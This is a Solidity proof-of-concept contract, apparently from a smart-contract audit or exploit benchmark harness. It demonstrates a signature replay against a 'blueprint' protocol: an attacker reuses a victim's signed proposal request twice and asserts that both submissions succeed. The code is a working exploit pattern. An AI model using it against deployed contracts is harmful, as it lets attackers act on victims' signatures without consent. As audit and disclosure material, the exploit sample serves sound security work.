// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_102_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256(bytes("replay-proposal-project"));
        string memory rec = "base64RecParam";
        string memory url = "https://example.com";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, rec, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndProposalRequestWithSig(pid, rec, url, sig);
        assertTrue(req1 != bytes32(0), "first signed proposal request failed");

        vm.prank(attacker);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndProposalRequestWithSig.selector,
                pid,
                rec,
                url,
                sig
            )
        );
        assertTrue(ok, "signature replay did not succeed");

        bytes32 req2 = abi.decode(ret, (bytes32));
        assertTrue(req2 != bytes32(0), "replayed requestID is zero");
    }
}
